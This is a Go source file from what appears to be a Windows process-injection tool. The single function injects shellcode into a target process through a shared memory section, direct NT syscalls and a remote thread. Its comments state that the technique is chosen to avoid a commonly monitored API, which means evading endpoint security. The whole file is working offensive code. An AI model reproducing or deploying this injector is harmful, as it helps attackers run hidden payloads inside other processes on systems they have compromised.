//go:build windows

package injector

import (
	"fmt"
	"go-inject/internal/winsys"
	"unsafe"
)

// injectSection uses a shared memory section (NtCreateSection + NtMapViewOfSection
// in both our process and the target) so the shellcode is written locally and
// becomes visible remotely without a NtWriteVirtualMemory call — avoiding a
// commonly-monitored API.
//
// Flow:
//  1. NtCreateSection → PAGE_EXECUTE_READWRITE, SEC_COMMIT, size = len(sc)
//  2. NtMapViewOfSection in self (PAGE_READWRITE) → local view
//  3. Copy shellcode into local view (no remote-write call)
//  4. NtUnmapViewOfSection from self
//  5. NtOpenProcess → target
//  6. NtMapViewOfSection in target (PAGE_EXECUTE_READ) → remote view
//  7. NtCreateThreadEx at remote view address
//  8. Wait, close handles
func injectSection(sc []byte, opts Options) error {
	size := uintptr(len(sc))

	// 1. Create a shared section: PAGE_EXECUTE_READWRITE (0x40), SEC_COMMIT (0x8000000)
	var hSection uintptr
	st := winsys.DoSyscall(winsys.SSNNtCreateSection,
		uintptr(unsafe.Pointer(&hSection)),
		0xF001F, // SECTION_ALL_ACCESS
		0,       // ObjectAttributes (anonymous)
		uintptr(unsafe.Pointer(&size)),
		0x40,        // PAGE_EXECUTE_READWRITE
		0x8000000,   // SEC_COMMIT
		0,           // FileHandle (pagefile-backed)
		0, 0, 0, 0)
	if st != 0 || hSection == 0 {
		return fmt.Errorf("NtCreateSection: 0x%08x", st)
	}
	defer closeHandle(hSection)

	// 2. Map local view as PAGE_READWRITE to write shellcode
	var localBase, viewSize uintptr
	viewSize = size
	st = winsys.DoSyscall(winsys.SSNNtMapViewOfSection,
		hSection,
		^uintptr(0), // NtCurrentProcess
		uintptr(unsafe.Pointer(&localBase)),
		0, 0, 0,
		uintptr(unsafe.Pointer(&viewSize)),
		2,    // ViewUnmap
		0,
		0x04, // PAGE_READWRITE
		0)
	if st != 0 || localBase == 0 {
		return fmt.Errorf("NtMapViewOfSection (local): 0x%08x", st)
	}

	// 3. Copy shellcode into local view — visible to remote after step 6
	dst := (*[1 << 30]byte)(unsafe.Pointer(localBase))
	copy(dst[:len(sc)], sc)
	zero(sc)

	// 4. Unmap local view (shellcode lives in the section, not the mapping)
	winsys.DoSyscall(winsys.SSNNtUnmapViewOfSection,
		^uintptr(0), localBase, 0, 0, 0, 0, 0, 0, 0, 0, 0)

	// 5. Open target process
	hProc, err := openTarget(opts.PID)
	if err != nil {
		return err
	}
	defer closeHandle(hProc)

	// 6. Map section into target as PAGE_EXECUTE_READ
	var remoteBase uintptr
	viewSize = size
	st = winsys.DoSyscall(winsys.SSNNtMapViewOfSection,
		hSection,
		hProc,
		uintptr(unsafe.Pointer(&remoteBase)),
		0, 0, 0,
		uintptr(unsafe.Pointer(&viewSize)),
		2,    // ViewUnmap
		0,
		0x20, // PAGE_EXECUTE_READ
		0)
	if st != 0 || remoteBase == 0 {
		return fmt.Errorf("NtMapViewOfSection (remote): 0x%08x", st)
	}

	// 7. Create thread at remote shellcode address
	var thread uintptr
	st = winsys.DoSyscall(winsys.SSNNtCreateThreadEx,
		uintptr(unsafe.Pointer(&thread)),
		0x1FFFFF, 0, hProc,
		remoteBase, 0, 0,
		0, 0, 0, 0)
	if st != 0 || thread == 0 {
		return fmt.Errorf("NtCreateThreadEx (section): 0x%08x", st)
	}

	winsys.DoSyscall(winsys.SSNNtWaitForSingleObject,
		thread, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
	closeHandle(thread)
	return nil
}
